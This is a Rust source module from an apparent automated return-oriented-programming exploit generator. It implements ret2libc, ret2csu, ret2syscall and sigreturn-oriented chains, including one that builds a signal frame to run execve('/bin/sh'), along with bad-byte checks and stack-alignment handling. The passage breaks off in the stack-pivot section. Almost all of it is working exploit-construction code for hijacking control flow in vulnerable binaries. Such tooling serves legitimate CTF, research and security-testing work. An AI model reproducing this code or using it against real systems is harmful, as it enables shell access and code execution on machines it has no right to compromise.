//! M3b - ordered fallback synthesis strategies over the semantic gadget set.
//!
//! The M3a planner answers one question: given a goal expressed purely in
//! registers and a gadget set, what is the cheapest constraint-satisfying
//! direct ROP chain. Plenty of targets cannot be reached that way. A binary may
//! have no `pop rdx; ret`, the call may have to go through a resolved libc
//! symbol, the only usable path may be the `__libc_csu_init` widget pair, a
//! syscall may be the only primitive, or control may have to leave through an
//! indirect branch. This module owns those techniques and the ladder that tries
//! them in order.
//!
//! # The ladder
//!
//! [`DEFAULT_STRATEGY_ORDER`] is the fallback order: the direct planner first,
//! then the call-oriented strategies, then the syscall and sigreturn ones, then
//! the control-flow-transfer ones. Each strategy declares which goals it can
//! serve ([`StrategyOrchestrator::handles`]); the orchestrator walks the ladder
//! and skips the rest, so a `Syscall` goal is never handed to a libc strategy.
//!
//! A strategy that cannot run at all reports
//! [`RopError::StrategyUnavailable`] naming itself and the precondition it
//! lacked. That is how a caller learns the difference between "this binary has
//! no `pop rdi`" and "you never told me where libc is".
//!
//! # Constraints
//!
//! Every strategy validates every word it is about to emit - gadget addresses,
//! stack immediates, the dispatched callee address and the signal frame - before
//! the word enters the plan, and checks the final length against
//! [`ChainConstraints::max_bytes`] afterwards. Nothing is repaired after the
//! fact. A strategy that builds its own layout rather than running the graph
//! search ([`ret2csu`], [`srop_execve`], [`jop`], [`cop`]) enforces exactly the
//! same rules on the words it places by hand.
//!
//! # Stack alignment
//!
//! Two kinds of correction exist, and the difference matters:
//!
//! * [`ret2libc`], [`jop`] and [`cop`] can insert a parity slip gadget between
//!   the argument setup and the dispatcher, because that slot is reached by a
//!   normal return and carries no meaning of its own.
//! * [`ret2csu`] cannot. The six words the argument bank pops must be followed
//!   immediately by the transfer widget's address, so the residue at the
//!   callee's first instruction is fixed by the bank layout. A mismatch is
//!   reported as [`RopError::UnalignedStack`], never papered over.

use crate::rop::arch::TargetArch;
use crate::rop::error::{RopError, SolverStrategy};
use crate::rop::semantics::{Effect, GadgetSummary, MemOp, Reg, TerminalKind};
use crate::rop::solver::{
    arg_registers, serialize_word, syscall_registers, ChainConstraints, ConstraintAwarePlanner,
    RopChainPlan, SynthesisGoal,
};
use crate::srop_tools::SigreturnFrameX64;
use std::collections::BTreeMap;

/// The fallback ladder, tried in this order.
pub const DEFAULT_STRATEGY_ORDER: [SolverStrategy; 8] = [
    SolverStrategy::DirectRop,
    SolverStrategy::Ret2Libc,
    SolverStrategy::Ret2Csu,
    SolverStrategy::Ret2Syscall,
    SolverStrategy::Srop,
    SolverStrategy::StackPivot,
    SolverStrategy::Jop,
    SolverStrategy::Cop,
];

/// `rt_sigreturn` syscall number on x86-64.
pub const RT_SIGRETURN_NR: u64 = 15;

/// `execve` syscall number on x86-64.
pub const EXECVE_NR: u64 = 59;

/// User code segment selector restored by the signal frame (`__USER_CS`).
const CODE64_CS: u64 = 0x33;

/// Interrupt-enable bit, the only `RFLAGS` bit a restored context needs set.
const DEFAULT_EFLAGS: u64 = 0x202;

/// At most this many parity slips are inserted before a dispatched callee.
const MAX_ALIGNMENT_SLIPS: usize = 4;

/// The `__libc_csu_init` argument bank, in the order the widget pops it.
const CSU_ARG_BANK: [Reg; 6] = [Reg::Rbx, Reg::Rbp, Reg::R12, Reg::R13, Reg::R14, Reg::R15];

// ---------------------------------------------------------------------------
// CONTEXT
// ---------------------------------------------------------------------------

/// A libc function resolved to an address, the only thing a ret2libc chain
/// needs beyond its arguments.
///
/// The address is supplied by the caller: it comes from a libc base plus a
/// symbol offset, from a leak, or from a libc-database lookup. Nothing here
/// assumes a distribution-specific offset.
#[derive(Debug, Clone, PartialEq, Eq)]
pub struct LibcTarget {
    /// Symbol name, used in diagnostics only.
    pub symbol: String,
    /// Absolute virtual address of the function.
    pub address: u64,
}

impl LibcTarget {
    /// Builds a resolved libc target.
    pub fn new(symbol: impl Into<String>, address: u64) -> Self {
        Self {
            symbol: symbol.into(),
            address,
        }
    }
}

impl std::fmt::Display for LibcTarget {
    fn fmt(&self, f: &mut std::fmt::Formatter<'_>) -> std::fmt::Result {
        write!(f, "{}@0x{:x}", self.symbol, self.address)
    }
}

/// Everything a strategy works against: the architecture, the gadget set and
/// the constraints, borrowed for the lifetime of one synthesis pass.
#[derive(Debug, Clone)]
pub struct StrategyContext<'a> {
    arch: TargetArch,
    big_endian: bool,
    gadgets: &'a [GadgetSummary],
    constraints: ChainConstraints,
}

impl<'a> StrategyContext<'a> {
    /// Creates a context over an extracted gadget set.
    ///
    /// `stack_alignment` is honoured as given; `0` disables alignment
    /// enforcement, which is the documented "disabled" value for
    /// [`ChainConstraints`].
    pub fn new(
        arch: TargetArch,
        gadgets: &'a [GadgetSummary],
        constraints: ChainConstraints,
    ) -> Self {
        Self {
            arch,
            big_endian: false,
            gadgets,
            constraints,
        }
    }

    /// Selects big-endian word serialization (default is little-endian).
    ///
    /// Constraint validation follows this flag, so a bad-byte ban is checked
    /// against the bytes that would really be written.
    pub fn with_big_endian(mut self, big_endian: bool) -> Self {
        self.big_endian = big_endian;
        self
    }

    /// Target architecture.
    pub fn arch(&self) -> TargetArch {
        self.arch
    }

    /// Gadget set under consideration.
    pub fn gadgets(&self) -> &[GadgetSummary] {
        self.gadgets
    }

    /// Constraints every emitted word is checked against.
    pub fn constraints(&self) -> &ChainConstraints {
        &self.constraints
    }

    /// Whether words are serialized big-endian.
    pub fn big_endian(&self) -> bool {
        self.big_endian
    }

    /// Pointer width of the target.
    pub fn pointer_size(&self) -> usize {
        self.arch.pointer_size()
    }

    fn align(&self) -> u64 {
        u64::from(self.constraints.stack_alignment)
    }

    fn new_plan(&self) -> RopChainPlan {
        RopChainPlan::new(self.arch, self.big_endian, self.constraints.pad_word)
    }

    /// Whether `word` is writable into the payload.
    fn word_ok(&self, word: u64) -> bool {
        let bytes = serialize_word(word, self.pointer_size(), self.big_endian);
        self.constraints.bad_byte_in_slice(&bytes).is_none()
    }

    /// Rejects `word` with a structured diagnostic naming `context`.
    fn require_word(&self, word: u64, context: &str) -> Result<(), RopError> {
        let bytes = serialize_word(word, self.pointer_size(), self.big_endian);
        match self.constraints.bad_byte_in_slice(&bytes) {
            None => Ok(()),
            Some((_, byte)) => Err(RopError::BadByteConflict {
                context: context.to_string(),
                byte,
            }),
        }
    }

    /// Whether executing `effect` would clobber a register the caller asked to
    /// preserve. The stack pointer is exempt: every chain moves it.
    fn clobbers_preserved(&self, effect: &Effect) -> bool {
        effect.clobbers.iter().any(|reg| {
            self.constraints.is_preservable(*reg) && self.constraints.preserve_regs.contains(reg)
        })
    }

    fn run_planner(
        &self,
        goal: SynthesisGoal,
        gadgets: Vec<GadgetSummary>,
    ) -> Result<RopChainPlan, RopError> {
        ConstraintAwarePlanner::new(self.arch, gadgets, self.constraints.clone(), goal)
            .with_big_endian(self.big_endian)
            .plan()
    }

    /// Gadgets that may appear *inside* a chain finished by a dispatched word:
    /// return-terminated only, because anything else would take control away
    /// before the dispatched address was ever popped.
    fn setup_gadgets(&self) -> Vec<GadgetSummary> {
        self.gadgets
            .iter()
            .filter(|g| is_return_terminated(&g.effect))
            .filter(|g| !self.clobbers_preserved(&g.effect))
            .cloned()
            .collect()
    }

    /// The cheapest gadget that only shifts stack parity by one word.
    fn plain_ret_gadget(&self) -> Option<GadgetSummary> {
        self.gadgets
            .iter()
            .filter(|g| is_return_terminated(&g.effect))
            .filter(|g| g.effect.popped.is_empty() && g.effect.sp_delta == 0)
            .filter(|g| self.word_ok(g.address))
            .filter(|g| !self.clobbers_preserved(&g.effect))
            .min_by_key(|g| (g.cost, g.address))
            .cloned()
    }

    fn check_length(&self, plan: &RopChainPlan) -> Result<(), RopError> {
        if let Some(max) = self.constraints.max_bytes {
            if plan.bytes.len() > max {
                return Err(RopError::LengthExceeded {
                    max_bytes: max,
                    actual_bytes: plan.bytes.len(),
                });
            }
        }
        Ok(())
    }
}

// ---------------------------------------------------------------------------
// TERMINAL PREDICATES
// ---------------------------------------------------------------------------

/// The instruction name of a syscall-family terminator, if it is one.
pub fn syscall_trap_name(terminal: &TerminalKind) -> Option<&'static str> {
    match terminal {
        TerminalKind::Syscall => Some("syscall"),
        TerminalKind::Int80 => Some("int 0x80"),
        TerminalKind::Sysenter => Some("sysenter"),
        TerminalKind::Svc => Some("svc"),
        TerminalKind::Ecall => Some("ecall"),
        _ => None,
    }
}

/// Whether the effect finishes in a return.
pub fn is_return_terminated(effect: &Effect) -> bool {
    matches!(effect.terminal, TerminalKind::Ret { .. })
}

/// Stack residue the target ABI expects at a callee's first instruction.
///
/// A return-based dispatch has to reproduce this residue because no `call`
/// instruction pushed a return address: `x86_64` wants `rsp % 16 == 8` there and
/// `i386` wants `esp % 16 == 12`. AAPCS64 and the RISC-V psABI want the stack
/// pointer aligned at the call boundary.
fn entry_expectation(arch: TargetArch, align: u64) -> u64 {
    if align == 0 {
        return 0;
    }
    let expect: u64 = match arch {
        TargetArch::X64 => 8,
        TargetArch::X86 => 12,
        TargetArch::Arm | TargetArch::ArmThumb | TargetArch::AArch64 | TargetArch::RiscV64 => 0,
    };
    expect % align
}

/// Inserts parity slips before a dispatched word until the residue at the
/// dispatch point matches the ABI.
///
/// `plus` is the pointer width for a return-dispatched callee (the popped
/// address leaves `rsp` one word past the dispatched slot) and `0` for an
/// indirect `call`, whose push lands in the dispatcher's own slot.
fn enforce_alignment(
    ctx: &StrategyContext,
    plan: &mut RopChainPlan,
    plus: u64,
    repairable: bool,
) -> Result<(), RopError> {
    let align = ctx.align();
    if align == 0 {
        return Ok(());
    }
    let expect = entry_expectation(ctx.arch(), align);
    let mut residue = (plan.bytes.len() as u64 + plus) % align;
    let mut slips = 0usize;
    while residue != expect {
        if !repairable || slips >= MAX_ALIGNMENT_SLIPS {
            return Err(RopError::UnalignedStack {
                required: ctx.constraints.stack_alignment,
                actual_mod: residue as u8,
                missing_ret_gadget: repairable,
            });
        }
        match ctx.plain_ret_gadget() {
            Some(slip) => plan.add_gadget(slip),
            None => {
                return Err(RopError::UnalignedStack {
                    required: ctx.constraints.stack_alignment,
                    actual_mod: residue as u8,
                    missing_ret_gadget: true,
                })
            }
        }
        residue = (plan.bytes.len() as u64 + plus) % align;
        slips += 1;
    }
    Ok(())
}

// ---------------------------------------------------------------------------
// RET2LIBC
// ---------------------------------------------------------------------------

/// Builds an ABI-conformant call to a resolved libc function.
///
/// The argument registers come from [`arg_registers`] for the target
/// architecture, so the same code lays out a System V `x86_64` call, an `i386`
/// `cdecl` call with its arguments on the stack, and the AArch64, ARM and
/// RISC-V register conventions.
///
/// The argument setup is searched as a plain register goal over
/// return-terminated gadgets only, which leaves the callee address as the word
/// the last setup gadget's `ret` pops. A parity slip is inserted between the
/// setup and that word when the ABI residue requires it.
pub fn ret2libc(
    ctx: &StrategyContext,
    libc: &LibcTarget,
    args: &[u64],
) -> Result<RopChainPlan, RopError> {
    ctx.require_word(libc.address, &format!("ret2libc target '{}'", libc.symbol))?;

    let arg_regs = arg_registers(ctx.arch(), args.len())?;
    let mut need = BTreeMap::new();
    for (reg, value) in arg_regs.iter().zip(args.iter()) {
        ctx.require_word(*value, &format!("ret2libc argument for {}", reg))?;
        need.insert(*reg, *value);
    }

    let mut plan = if need.is_empty() {
        ctx.new_plan()
    } else {
        ctx.run_planner(SynthesisGoal::SetRegisters(need), ctx.setup_gadgets())?
    };

    let ptr = ctx.pointer_size() as u64;
    enforce_alignment(ctx, &mut plan, ptr, true)?;

    plan.stack_consumed = plan.bytes.len();
    plan.add_word(libc.address);
    if ctx.arch() == TargetArch::X86 {
        for arg in args {
            plan.add_word(*arg);
        }
    }

    ctx.check_length(&plan)?;
    Ok(plan)
}

// ---------------------------------------------------------------------------
// RET2CSU
// ---------------------------------------------------------------------------

/// How the `csu` transfer widget reaches its callee.
#[derive(Debug, Clone, Copy, PartialEq, Eq)]
pub enum CsuAccess {
    /// `call reg`: the bank slot for the dispatch register holds the callee's
    /// address directly.
    Direct,
    /// `call qword [reg + rbx*8]`: the bank slot for the dispatch register holds
    /// a pointer to the word that holds the callee's address. The classic gcc
    /// form, and the reason a pointer slot has to be supplied by the caller.
    Memory,
}

impl CsuAccess {
    /// Whether the callee address lives in a pointed-to word rather than in the
    /// payload.
    pub fn needs_function_slot(self) -> bool {
        matches!(self, CsuAccess::Memory)
    }
}

/// The `__libc_csu_init` widget pair and the transfer it implements.
///
/// `x86_64` binaries built with the traditional `csu` prologue contain two
/// fragments that together form a multi-argument call without any
/// `pop rdi/rsi/rdx` gadget:
///
/// * the argument bank, `pop rbx; pop rbp; pop r12; pop r13; pop r14; pop r15;
/// ret`;
/// * the transfer, `mov rdx, r1X; mov rsi, r1Y; mov edi, r1Zd; call ...`.
///
/// The source registers of the moves are read out of the gadget's own
/// [`Effect`] rather than assumed, so a compiler that assigns the bank
/// differently is still handled.
///
/// # The `edi` transfer
///
/// gcc emits `mov edi, r13d`: a 32-bit move whose destination is a sub-register.
/// The M2b lifter models such a write as a clobber of the full register without
/// a `reg_moves` entry, because the value is the low half of the source and the
/// upper half is zeroed. When the modelled effect has no `rdi` move, the mapping
/// is recovered from the single disassembled `mov edi, <reg>` in the same
/// gadget, and [`CsuPair::first_arg_transfer_modelled`] records that the source
/// came from the instruction text rather than from the semantic model. Nothing
/// else in the pair is inferred that way.
#[derive(Debug, Clone, PartialEq, Eq)]
pub struct CsuPair {
    /// The six-register pop widget.
    pub pop_widget: GadgetSummary,
    /// The register-bank-to-ABI-register move plus indirect call widget.
    pub call_widget: GadgetSummary,
    /// How the transfer reaches its callee.
    pub access: CsuAccess,
    /// Source register of `rdi`.
    pub first_arg_source: Reg,
    /// Source register of `rsi`.
    pub second_arg_source: Reg,
    /// Source register of `rdx`.
    pub third_arg_source: Reg,
    /// Register holding the callee address (direct) or the pointer to it
    /// (memory).
    pub call_base: Reg,
    /// Whether `rdi` is loaded with a 32-bit move, which truncates argument 1.
    pub narrow_first_arg: bool,
    /// Whether the `rdi` transfer came from the semantic model rather than from
    /// the instruction text. See the type-level documentation.
    pub first_arg_transfer_modelled: bool,
}

impl CsuPair {
    /// Addresses of the two widgets, in execution order.
    pub fn addresses(&self) -> (u64, u64) {
        (self.pop_widget.address, self.call_widget.address)
    }
}

/// Fields of a transfer widget that do not depend on the argument bank.
#[derive(Debug, Clone)]
struct TransferWidget {
    call_widget: GadgetSummary,
    access: CsuAccess,
    first_arg_source: Reg,
    second_arg_source: Reg,
    third_arg_source: Reg,
    call_base: Reg,
    narrow_first_arg: bool,
    first_arg_transfer_modelled: bool,
}

/// Finds the cheapest `__libc_csu_init` widget pair in `gadgets`.
///
/// A transfer widget must end on an indirect call and transport at least `rsi`
/// and `rdx` from the argument bank; `rdi` is taken from the semantic model when
/// it is there and from the `mov edi, <reg>` instruction otherwise.
///
/// Selection is deterministic: the pair with the lowest combined gadget cost
/// wins, ties broken by the argument-bank address and then the transfer address.
pub fn detect_csu_pair(gadgets: &[GadgetSummary]) -> Option<CsuPair> {
    let mut pop_widgets: Vec<&GadgetSummary> = gadgets
        .iter()
        .filter(|g| is_return_terminated(&g.effect))
        .filter(|g| {
            g.effect.popped.len() == CSU_ARG_BANK.len()
                && CSU_ARG_BANK
                    .iter()
                    .all(|reg| g.effect.popped.iter().any(|(popped, _)| popped == reg))
        })
        .collect();
    pop_widgets.sort_by_key(|g| (g.cost, g.address));

    let mut call_widgets: Vec<TransferWidget> = gadgets
        .iter()
        .filter_map(describe_transfer_widget)
        .collect();
    call_widgets.sort_by_key(|w| (w.call_widget.cost, w.call_widget.address, w.call_base));

    let rank = |pair: &CsuPair| {
        (
            pair.pop_widget.cost + pair.call_widget.cost,
            pair.pop_widget.address,
            pair.call_widget.address,
        )
    };
    let mut best: Option<CsuPair> = None;
    for pop in &pop_widgets {
        for transfer in &call_widgets {
            let candidate = CsuPair {
                pop_widget: (*pop).clone(),
                call_widget: transfer.call_widget.clone(),
                access: transfer.access,
                first_arg_source: transfer.first_arg_source,
                second_arg_source: transfer.second_arg_source,
                third_arg_source: transfer.third_arg_source,
                call_base: transfer.call_base,
                narrow_first_arg: transfer.narrow_first_arg,
                first_arg_transfer_modelled: transfer.first_arg_transfer_modelled,
            };
            match &best {
                Some(current) if rank(current) <= rank(&candidate) => {}
                _ => best = Some(candidate),
            }
        }
    }
    best
}

/// Reads the register-bank mapping out of a transfer widget, if it is one.
fn describe_transfer_widget(call: &GadgetSummary) -> Option<TransferWidget> {
    let TerminalKind::IndirectCall(base) = call.effect.terminal else {
        return None;
    };
    let access = if call
        .effect
        .mem_ops
        .iter()
        .any(|op| matches!(op, MemOp::Read { base: b, .. } if *b == base))
    {
        CsuAccess::Memory
    } else {
        CsuAccess::Direct
    };

    let source_of = |dst: Reg| {
        call.effect
            .reg_moves
            .iter()
            .find(|(d, _)| *d == dst)
            .map(|(_, src)| *src)
    };
    // `rsi` and `rdx` are full-width moves and must be modelled.
    let second_arg_source = source_of(Reg::Rsi)?;
    let third_arg_source = source_of(Reg::Rdx)?;

    // `rdi` arrives as a 32-bit move that the lifter records as a clobber only,
    // so fall back to the single `mov edi, <bank register>` instruction.
    let edi_instruction = call.instructions.iter().find_map(|insn| edi_source(insn));
    let narrow_first_arg = edi_instruction.is_some();
    let (first_arg_source, first_arg_transfer_modelled) = match source_of(Reg::Rdi) {
        Some(src) => (src, true),
        None => (csu_bank_register(edi_instruction?)?, false),
    };

    Some(TransferWidget {
        call_widget: call.clone(),
        access,
        first_arg_source,
        second_arg_source,
        third_arg_source,
        call_base: base,
        narrow_first_arg,
        first_arg_transfer_modelled,
    })
}

/// Source operand of a `mov edi, <operand>` instruction, if this is one.
fn edi_source(instruction: &str) -> Option<&str> {
    let operands = instruction.strip_prefix("mov ")?;
    let (dst, src) = operands.split_once(',')?;
    if dst.trim() == "edi" {
        Some(src.trim())
    } else {
        None
    }
}

/// Maps an operand spelling of a bank register back to it.
///
/// Only the six bank registers are recognised: anything else means the widget is
/// not the `csu` idiom, and detection fails rather than guessing.
fn csu_bank_register(operand: &str) -> Option<Reg> {
    match operand.trim() {
        "rbx" | "ebx" => Some(Reg::Rbx),
        "rbp" | "ebp" => Some(Reg::Rbp),
        "r12" | "r12d" => Some(Reg::R12),
        "r13" | "r13d" => Some(Reg::R13),
        "r14" | "r14d" => Some(Reg::R14),
        "r15" | "r15d" => Some(Reg::R15),
        _ => None,
    }
}

/// Synthesizes a three-argument call through the `csu` widget pair.
///
/// `target` is the callee. With [`CsuAccess::Direct`] its address is written into
/// the bank slot of the dispatch register, so it appears literally in the
/// payload and is validated against the byte constraints. With
/// [`CsuAccess::Memory`] the widget reads the callee out of `[reg + rbx*8]`, so
/// `function_slot` names the address of that pointer word and `target` never
/// enters the payload.
///
/// The widget reaches `rdi` through a 32-bit move, so an argument larger than
/// `u32::MAX` is refused rather than silently truncated.
pub fn ret2csu(
    ctx: &StrategyContext,
    pair: &CsuPair,
    target: u64,
    function_slot: Option<u64>,
    args: &[u64],
) -> Result<RopChainPlan, RopError> {
    if ctx.arch() != TargetArch::X64 {
        return Err(RopError::StrategyUnavailable {
            strategy: SolverStrategy::Ret2Csu,
            reason: format!(
                "the csu widget pair is an x86_64 idiom, not a {} one",
                ctx.arch()
            ),
        });
    }
    if args.len() > 3 {
        return Err(RopError::StrategyUnavailable {
            strategy: SolverStrategy::Ret2Csu,
            reason: format!(
                "the csu widget transports at most 3 arguments, goal requests {}",
                args.len()
            ),
        });
    }
    if pair.narrow_first_arg {
        if let Some(arg) = args.first() {
            if *arg > u64::from(u32::MAX) {
                return Err(RopError::StrategyUnavailable {
                    strategy: SolverStrategy::Ret2Csu,
                    reason: format!(
                        "argument 1 is loaded with a 32-bit move, 0x{:x} does not fit",
                        arg
                    ),
                });
            }
        }
    }

    // The bank slot for the dispatch register carries either the callee itself
    // or the pointer the widget dereferences.
    let base_value = match pair.access {
        CsuAccess::Direct => {
            ctx.require_word(target, "csu callee address")?;
            target
        }
        CsuAccess::Memory => {
            let slot = function_slot.ok_or_else(|| RopError::StrategyUnavailable {
                strategy: SolverStrategy::Ret2Csu,
                reason: "the transfer widget calls through a pointer, so a function \
                         pointer slot is required"
                    .to_string(),
            })?;
            ctx.require_word(slot, "csu function pointer slot")?;
            slot
        }
    };

    ctx.require_word(pair.pop_widget.address, "csu argument bank")?;
    ctx.require_word(pair.call_widget.address, "csu transfer widget")?;

    let mut bank: BTreeMap<Reg, u64> = BTreeMap::new();
    bank.insert(Reg::Rbx, 0); // index of the slot inside the pointer table
    bank.insert(Reg::Rbp, 1); // loop bound: exactly one iteration
    let roles: [(Reg, u64, &str); 4] = [
        (pair.call_base, base_value, "csu dispatch register"),
        (
            pair.first_arg_source,
            args.first().copied().unwrap_or(ctx.constraints.pad_word),
            "csu argument 1",
        ),
        (
            pair.second_arg_source,
            args.get(1).copied().unwrap_or(ctx.constraints.pad_word),
            "csu argument 2",
        ),
        (
            pair.third_arg_source,
            args.get(2).copied().unwrap_or(ctx.constraints.pad_word),
            "csu argument 3",
        ),
    ];
    for (reg, value, role) in roles {
        if !CSU_ARG_BANK.contains(&reg) {
            return Err(RopError::StrategyUnavailable {
                strategy: SolverStrategy::Ret2Csu,
                reason: format!("{} is {}, which the argument bank never pops", role, reg),
            });
        }
        if let Some(previous) = bank.insert(reg, value) {
            let _ = previous;
            return Err(RopError::StrategyUnavailable {
                strategy: SolverStrategy::Ret2Csu,
                reason: format!(
                    "{} shares the bank register {} with another role, so one value would \
                     overwrite the other",
                    role, reg
                ),
            });
        }
        if args.is_empty() && role.starts_with("csu argument") {
            // Unused argument slots are filler and are checked as filler.
            if !ctx.word_ok(value) {
                let byte = serialize_word(value, ctx.pointer_size(), ctx.big_endian())
                    .into_iter()
                    .find(|b| !ctx.constraints.byte_ok(*b))
                    .unwrap_or(0);
                return Err(RopError::BadByteConflict {
                    context: "csu pad word".to_string(),
                    byte,
                });
            }
        } else {
            ctx.require_word(value, role)?;
        }
    }

    let mut plan = ctx.new_plan();
    plan.add_gadget(pair.pop_widget.clone());
    plan.stack_consumed = plan.bytes.len();
    for (reg, _) in &pair.pop_widget.effect.popped {
        let value = *bank.get(reg).ok_or_else(|| RopError::StrategyUnavailable {
            strategy: SolverStrategy::Ret2Csu,
            reason: format!("the argument bank pops {}, which has no assigned role", reg),
        })?;
        plan.add_word(value);
    }

    // The transfer widget is reached by the bank's `ret`, and its own `call`
    // pushes a return address into that same slot, so the stack pointer at the
    // callee's first instruction is this offset exactly. No slip word can go
    // here: the six popped words must be followed immediately by the transfer
    // widget's address, so a mismatch is reported, never repaired.
    let callee_offset = plan.bytes.len() as u64;
    let align = ctx.align();
    if align != 0 {
        let residue = callee_offset % align;
        let expect = entry_expectation(ctx.arch(), align);
        if residue != expect {
            return Err(RopError::UnalignedStack {
                required: ctx.constraints.stack_alignment,
                actual_mod: residue as u8,
                missing_ret_gadget: false,
            });
        }
    }
    plan.add_gadget(pair.call_widget.clone());

    ctx.check_length(&plan)?;
    Ok(plan)
}

// ---------------------------------------------------------------------------
// RET2SYSCALL
// ---------------------------------------------------------------------------

/// Builds a syscall with the architecture's own number and argument registers.
///
/// The number goes to `rax`/`eax` on x86, `x8` on AArch64, `r7` on ARM and `a7`
/// (`x17`) on RISC-V; arguments follow [`syscall_registers`]. The chain is
/// finished by whichever of `syscall`, `int 0x80`, `svc` or `ecall` the gadget
/// set actually contains, and the search refuses any chain that would reach a
/// normal `ret` instead.
pub fn ret2syscall(
    ctx: &StrategyContext,
    number: u64,
    args: &[u64],
) -> Result<RopChainPlan, RopError> {
    let (number_reg, arg_regs) = syscall_registers(ctx.arch(), args.len())?;
    let traps: Vec<&'static str> = ctx
        .gadgets()
        .iter()
        .filter_map(|g| syscall_trap_name(&g.effect.terminal))
        .collect();
    if traps.is_empty() {
        return Err(RopError::StrategyUnavailable {
            strategy: SolverStrategy::Ret2Syscall,
            reason: format!(
                "no syscall trap gadget (syscall/int 0x80/svc/ecall) in the gadget set for {}",
                ctx.arch()
            ),
        });
    }

    ctx.require_word(number, &format!("syscall number for {}", number_reg))?;
    for (reg, value) in arg_regs.iter().zip(args.iter()) {
        ctx.require_word(*value, &format!("syscall argument for {}", reg))?;
    }

    let plan = ctx.run_planner(
        SynthesisGoal::Syscall {
            number,
            args: args.to_vec(),
        },
        ctx.gadgets().to_vec(),
    )?;
    ctx.check_length(&plan)?;
    Ok(plan)
}

// ---------------------------------------------------------------------------
// SROP
// ---------------------------------------------------------------------------

/// Field names of the x86-64 signal frame, in the order the kernel reads them.
///
/// Thirty-one pointer-sized fields, so the frame is exactly
/// [`SIGRETURN_FRAME_BYTES`] long: the `rt_sigframe` payload the kernel consumes
/// on `rt_sigreturn`.
pub const SIGRETURN_FRAME_FIELDS: [&str; 31] = [
    "uc_flags",
    "uc_link",
    "ss_sp",
    "ss_flags",
    "ss_size",
    "r8",
    "r9",
    "r10",
    "r11",
    "r12",
    "r13",
    "r14",
    "r15",
    "di",
    "si",
    "bp",
    "bx",
    "dx",
    "ax",
    "cx",
    "sp",
    "ip",
    "flags",
    "csgsfs",
    "err",
    "trapno",
    "oldmask",
    "cr2",
    "fpstate",
    "__reserved",
    "sigmask",
];

/// Byte length of the x86-64 signal frame.
pub const SIGRETURN_FRAME_BYTES: usize = SIGRETURN_FRAME_FIELDS.len() * 8;

/// Flattens a signal frame into the words the kernel reads, in order.
///
/// `SigreturnFrameX64` carries the registers; the segment selectors are packed
/// into the single `csgsfs` word and the trailing `sigmask` is cleared, which is
/// what the interrupted context had.
pub fn sigreturn_frame_words(frame: &SigreturnFrameX64) -> Vec<u64> {
    let csgsfs = u64::from(frame.cs) | (u64::from(frame.gs) << 16) | (u64::from(frame.fs) << 32);
    vec![
        frame.uc_flags,
        frame.uc_link,
        frame.uc_stack_ss_sp,
        frame.uc_stack_ss_flags,
        frame.uc_stack_ss_size,
        frame.r8,
        frame.r9,
        frame.r10,
        frame.r11,
        frame.r12,
        frame.r13,
        frame.r14,
        frame.r15,
        frame.rdi,
        frame.rsi,
        frame.rbp,
        frame.rbx,
        frame.rdx,
        frame.rax,
        frame.rcx,
        frame.rsp,
        frame.rip,
        frame.eflags,
        csgsfs,
        frame.err,
        frame.trapno,
        frame.oldmask,
        frame.cr2,
        frame.fpstate,
        0, // __reserved
        0, // sigmask
    ]
}

/// Synthesizes `execve("/bin/sh", NULL, NULL)` through `rt_sigreturn`.
///
/// The chain loads `rax` with 15, executes a `syscall` instruction, and lays a
/// complete [`SIGRETURN_FRAME_BYTES`]-byte signal frame immediately after it.
/// The kernel then restores the frame, which resumes on the same `syscall`
/// instruction with `rax = 59` and `rdi` pointing at `/bin/sh`, so the second
/// entry performs the `execve`.
///
/// `sp` and every other non-essential field are filled with
/// [`ChainConstraints::pad_word`]: the correct stack pointer depends on where the
/// payload lands, so the caller patches it through
/// [`RopChainPlan::srop_frame_offset`].
///
/// `int 0x80` is deliberately rejected as the trap: on `x86_64` it selects the
/// 32-bit ABI and cannot perform `rt_sigreturn` on a 64-bit frame.
pub fn srop_execve(ctx: &StrategyContext, binsh_addr: u64) -> Result<RopChainPlan, RopError> {
    if ctx.arch() != TargetArch::X64 {
        return Err(RopError::StrategyUnavailable {
            strategy: SolverStrategy::Srop,
            reason: format!(
                "the signal frame layout is modeled for x86_64 only, not {}",
                ctx.arch()
            ),
        });
    }

    let syscall_gadget = ctx
        .gadgets()
        .iter()
        .filter(|g| g.effect.terminal == TerminalKind::Syscall)
        .min_by_key(|g| (g.cost, g.address))
        .cloned()
        .ok_or_else(|| RopError::StrategyUnavailable {
            strategy: SolverStrategy::Srop,
            reason: "no `syscall` instruction in the gadget set; `int 0x80` is the 32-bit ABI \
                     and cannot perform rt_sigreturn on a 64-bit frame"
                .to_string(),
        })?;

    ctx.require_word(syscall_gadget.address, "sigreturn syscall gadget")?;
    ctx.require_word(binsh_addr, "sigreturn /bin/sh address")?;

    let mut need = BTreeMap::new();
    need.insert(Reg::Rax, RT_SIGRETURN_NR);
    let mut plan = ctx.run_planner(SynthesisGoal::SetRegisters(need), ctx.setup_gadgets())?;
    if plan.bytes.is_empty() {
        return Err(RopError::StrategyUnavailable {
            strategy: SolverStrategy::Srop,
            reason: format!(
                "no gadget can load rax with the rt_sigreturn number {}",
                RT_SIGRETURN_NR
            ),
        });
    }
    plan.add_gadget(syscall_gadget.clone());

    // The syscall instruction leaves rsp on the first frame word.
    plan.stack_consumed = plan.bytes.len();
    let mut frame = SigreturnFrameX64::new();
    frame.rax = EXECVE_NR;
    frame.rdi = binsh_addr;
    frame.rsi = 0;
    frame.rdx = 0;
    frame.rip = syscall_gadget.address;
    frame.eflags = DEFAULT_EFLAGS;
    frame.cs = CODE64_CS as u16;
    // The stack pointer the restored context resumes with depends on where the
    // payload lands, which this layer does not know: the caller patches it.
    frame.rsp = ctx.constraints().pad_word;

    for (name, value) in SIGRETURN_FRAME_FIELDS
        .iter()
        .copied()
        .zip(sigreturn_frame_words(&frame))
    {
        if let Some((_, byte)) =
            ctx.constraints()
                .bad_byte_in_slice(&serialize_word(value, 8, ctx.big_endian()))
        {
            return Err(RopError::BadByteConflict {
                context: format!("sigreturn frame field '{}'", name),
                byte,
            });
        }
        plan.srop_frame_offsets
            .insert(name.to_string(), plan.bytes.len());
        plan.add_word(value);
    }

    ctx.check_length(&plan)?;
    Ok(plan)
}

// ---------------------------------------------------------------------------
// STACK PIVOT
// ---------------------------------------------------------------------------

/// Moves the stack pointer to `new_sp` through a pivot gadget.
///
/// Candidates are the gadgets whose [`Effect::sp_pivot`] records `rsp <- reg +
/// disp`: `xchg rsp, reg`, `mov rsp, reg`, `leave` (`rsp <- rbp + 8`) and the
/// `add rsp, N` forms all lift to that expression. The register the pivot reads
/// is set by the ordinary graph search, so `xchg rsp, rax` is satisfied by a
